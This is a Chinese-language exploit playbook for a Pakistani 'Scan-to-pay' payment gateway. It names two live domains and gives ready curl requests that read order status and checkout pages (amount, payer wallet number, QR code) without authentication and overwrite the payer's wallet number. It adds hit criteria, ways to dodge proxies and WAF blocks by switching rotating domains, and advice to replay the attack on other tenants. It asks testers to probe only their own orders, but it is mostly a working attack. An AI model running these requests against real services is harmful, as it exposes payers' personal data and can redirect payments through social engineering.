# 第三方 Scan-to-pay 收款网关 收银台订单接口未授权读/写（/pkr/payment/*）

## 适用面
面向巴基斯坦市场（JazzCash 等本地钱包）的第三方「Scan-to-pay」聚合收款网关，收银台路径形如 /pkr/payment/*。
同一套后端常挂多个轮换域名（本例 www.wkosuwsd.org 与 www.lortus.info 行为完全一致，共享后端），
主域被墙/风控时直接换轮换域重放。

## 前置条件
- HTTPS 可达网关任一域名
- 只需一个属于本方的订单标识（二选一）：
  - 平台下单响应 THIRD_URL 里的 opaque 令牌
  - 收银台跳转页上的人类可读单号，形如 PKR9201PKR<9位数字>
- 无需登录、无需 Cookie / Access-Token / 签名
- 全程只打自有订单：先在自家平台下一笔最小金额未付单，取回单号再测；不要遍历他人订单

## 步骤

### 0. 负控与指纹
GET /pkr/payment/qr?platformOrderNo=<不存在的单号>
→ 200，约 1.4KB 静态页，<title>Payment Failed </title>
（真实订单才返回 ~37KB 收银台页；这个体量差是最可靠的正负对照）

### 1. 未授权读订单状态
curl -sk --noproxy '*' -X POST 'https://www.wkosuwsd.org/pkr/payment/qr/status' \
  -H 'Content-Type: application/json' \
  -d '{"platformOrderNo":"PKR9201PKR619285189"}'
→ 200 / 36B  {"code":0,"msg":"","data":"PENDING"}
轮换域同响应：https://www.lortus.info/pkr/payment/qr/status

### 2. 未授权读 PII 收银台页（金额 + 付款人钱包号 + 支付二维码）
curl -sk --noproxy '*' 'https://www.wkosuwsd.org/pkr/payment/qr?platformOrderNo=PKR9201PKR619285189'
→ 200 / ~37813B，页面文本含：
   Amount to pay PKR 100
   JazzCash 0301****409
   <img id="qrImage" src="data:image/png;base64,...">

### 3. 未授权写：覆盖订单上的付款人钱包号
curl -sk --noproxy '*' -X POST 'https://www.wkosuwsd.org/pkr/payment/input-account' \
  -H 'Content-Type: application/json' \
  -d '{"platformOrderNo":"PKR9201PKR619285189","paymentAccount":"03001234567"}'
→ 200 / 31B  {"code":0,"msg":"","data":true}

### 4. 回读确认写入生效
再次 GET /pkr/payment/qr?platformOrderNo=<同一单号>
→ 页面里的付款号码已变为新值（原号码被覆盖）

## 判据（三条同时成立才算命中）
1) qr/status 零凭据返回 {"code":0,...} 且 data 是业务状态串（PENDING/SUCCESS 等）
2) /pkr/payment/qr 返回 ~37KB 且含金额、钱包号、data:image 二维码
3) input-account 返回 {"code":0,"data":true}，且回读页面号码被替换

配套对照：
- 不存在的单号 → ~1.4KB 静态 "Payment Failed" 页（说明路由存在但不匹配数据）
- GET 方式请求 status/input-account → 405 Request method 'GET' not supported
- 兄弟写端点 /pkr/payment/{confirm,submit-utr,utr,notify,callback} 全 404
  → 证明返回 200 的两个路由是真实业务路由，不是 SPA fallback

## 失败常见原因
- 本机开 TUN/全局代理 → 拿到代理拦截页/首页：curl 加 --noproxy '*'，requests 用 trust_env=False
- 单号形态不对：必须带平台前缀 PKR9201PKR + 9 位数字；opaque 令牌要从 URL 原样取并做 URL 编码（+ / =）
- 只测一个域名：主域被墙/WAF 时换轮换域（同后端同行为）
- 用 GET 打写接口得到 405，不要误判为接口不存在

## 影响边界（本轮实测，勿夸大）
- 写入只改了订单上的付款账号展示值；订单状态恒 PENDING，无 SUCCESS / paidTime / txnId
- 平台侧订单仍 Unpaid、用户余额 0：未观测到订单翻转或平台入账
- 可读单号形态近似自增（619274776 → 619285189），但本轮未对他人订单投递，
  跨订单 IDOR/批量枚举影响为推断，未验证
- 实际危害：订单金额与付款人钱包号（PII）可被任意读取；收银台展示的收款账号可被任意
  合法巴基斯坦号码覆盖（误导付款/社工面）

## 同型扩散思路
同类第三方收银台常把 {qr,status,info,query,order} 一组端点在无鉴权状态下暴露，
用「不存在单号的负控体量差」可以快速区分真实业务路由与静态 fallback；
同一模板的多租户/多轮换域名逐个重放即可。